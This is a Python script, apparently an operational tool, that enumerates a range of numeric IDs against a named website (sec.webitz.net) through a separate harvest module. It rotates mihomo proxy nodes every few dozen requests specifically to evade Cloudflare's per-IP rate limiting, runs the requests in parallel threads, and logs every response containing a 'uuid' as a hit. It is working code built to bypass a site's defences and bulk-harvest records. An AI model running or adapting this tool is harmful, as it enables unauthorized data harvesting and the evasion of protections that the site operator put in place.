#!/usr/bin/env python3
"""节点轮换扫描：Cloudflare 单 IP 约 40 次就 429，所以每 per-node 次换一个 mihomo 节点。
   多线程（--threads）并发跑一批，提高吞吐。

用法:
  python3 rot_scan.py 10000 1000000 --per-node 30 --threads 4 --ctrl http://127.0.0.1:19090 \
      --proxy http://127.0.0.1:17990 --out results/rot.jsonl

依赖: 一个跑着多节点池的 mihomo（mixed-port 17990 / external-controller 19090，节点选择组=节点选择）。
"""
import argparse
import json
import os
import random
import time
from concurrent.futures import ThreadPoolExecutor

import requests
import urllib3

import harvest

urllib3.disable_warnings()


def get_nodes(ctrl):
    d = requests.get(ctrl + '/proxies', timeout=10).json()['proxies']
    alln = d['节点选择']['all']
    return [n for n in alln if n not in ('DIRECT', 'REJECT', 'PASS-RULE', '自动选择', 'GLOBAL')]


def switch(ctrl, name):
    requests.put(ctrl + '/proxies/' + requests.utils.quote('节点选择'), json={'name': name}, timeout=10)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('start', type=int)
    ap.add_argument('end', type=int)
    ap.add_argument('--per-node', type=int, default=30)
    ap.add_argument('--threads', type=int, default=4)
    ap.add_argument('--ctrl', default='http://127.0.0.1:19090')
    ap.add_argument('--proxy', default='http://127.0.0.1:17990')
    ap.add_argument('--out', default='results/rot.jsonl')
    args = ap.parse_args()

    os.makedirs(os.path.dirname(os.path.abspath(args.out)), exist_ok=True)
    prog = args.out + '.prog'
    i = args.start
    if os.path.exists(prog):
        try:
            d = int(open(prog).read().strip())
            if args.start <= d < args.end:
                i = d
        except Exception:
            pass

    nodes = get_nodes(args.ctrl)
    random.shuffle(nodes)
    ni = 0
    f = open(args.out, 'a')
    hits = 0
    while i < args.end:
        name = nodes[ni % len(nodes)]
        try:
            switch(args.ctrl, name)
        except Exception:
            pass
        time.sleep(1.0)
        batch = list(range(i, min(i + args.per_node, args.end)))
        with ThreadPoolExecutor(max_workers=args.threads) as ex:
            for x in ex.map(lambda k: harvest.one(k, 'https://sec.webitz.net', args.proxy, harvest.PATH_ENC), batch):
                if x and 'uuid' in x:
                    f.write(json.dumps(x) + '\n')
                    f.flush()
                    hits += 1
                    print('HIT', x, flush=True)
        i += len(batch)
        open(prog, 'w').write(str(i))
        ni += 1
        print('[%s] %d/%d hits=%d node=%s' % (time.strftime('%H:%M:%S'), i, args.end, hits, name[:40]), flush=True)
    f.close()
    print('DONE hits=%d' % hits)


if __name__ == '__main__':
    main()
